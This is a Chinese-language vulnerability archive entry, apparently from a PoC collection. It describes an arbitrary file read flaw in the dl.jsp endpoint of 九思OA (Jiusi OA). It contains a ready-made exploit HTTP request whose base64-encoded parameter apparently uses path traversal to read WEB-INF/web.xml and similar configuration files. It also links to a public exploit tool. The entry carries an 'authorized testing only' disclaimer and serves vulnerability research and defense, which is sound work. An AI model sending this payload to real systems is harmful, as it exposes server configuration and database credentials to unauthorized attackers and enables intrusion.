---
title: 九思OA /jsoa/dl.jsp 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取
vendor: 九思
product: 九思OA
published: '2024-11-29'
poc: Public
language: http
source: https://gobysec.net/updates#Jiusi
biupoc_url: https://poc.biu.life/ti/pD9pRTgFTNwyExRuw0W3m1bEThLu_mPgXA5YIFlvY59pip6v0Vv8nL7QJNBnIFesZKO23HZOTFjo84iywRuclx3wgg
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3dl.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/idhalashao/article/details/143893436
- https://cn-sec.com/archives/3405557.html
- https://www.secevery.com/toBugInfo?id=1856621756834168834
- https://www.ddpoc.com/DVB-2024-8460.html
- https://cn-sec.com/archives/3423654.html
- https://cn-sec.com/archives/3425908.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/3166802.html
---

# 九思OA /jsoa/dl.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pD9pRTgFTNwyExRuw0W3m1bEThLu_mPgXA5YIFlvY59pip6v0Vv8nL7QJNBnIFesZKO23HZOTFjo84iywRuclx3wgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：九思OA
- **收录日期**：2024-11-29
- **PoC 状态**：Public

## 描述

九思OA产品，由北京九思协同软件有限公司（简称九思软件）开发，是一款面向企事业单位和政府机关的高端协同办公系统。致力于“打造管理神器，释放组织潜能”，为客户的信息化、数字化和智能化转型提供优质的方案、产品和服务。它融合了多种管理思想和OA接口技术，旨在帮助企业打破管理边界、整合信息孤岛，形成有序、实时、规范、开放、高效率、低成本、柔性、有凝聚力的管理环境和一体化的技术支撑环境。北京九思协同办公软件dl.jsp接口处存在任意文件读取漏洞，攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。

## PoC

```http
POST /jsoa/dl.jsp?JkZpbGVOYW1lPS4uLy4uLy4uL1dFQi1JTkYvd2ViLnhtbCZwYXRoPS9h HTTP/1.1
Host: 
User-Agent: Mozilla/153.0 (Phone; WoW64; Nexus; U; de) Presto/1094.344.993 BrowserNG/1507.816.1480
```

独立文件：[`pocs/2024/2024_九思oa-jsoa-dl-jsp-文件读取漏洞.http`](../../pocs/2024/2024_九思oa-jsoa-dl-jsp-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Jiusi
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E4%B9%9D%E6%80%9DOA/%E4%B9%9D%E6%80%9DOA%E6%8E%A5%E5%8F%A3dl.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/idhalashao/article/details/143893436
- https://cn-sec.com/archives/3405557.html
- https://www.secevery.com/toBugInfo?id=1856621756834168834
- https://www.ddpoc.com/DVB-2024-8460.html
- https://cn-sec.com/archives/3423654.html
- https://cn-sec.com/archives/3425908.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/3166802.html
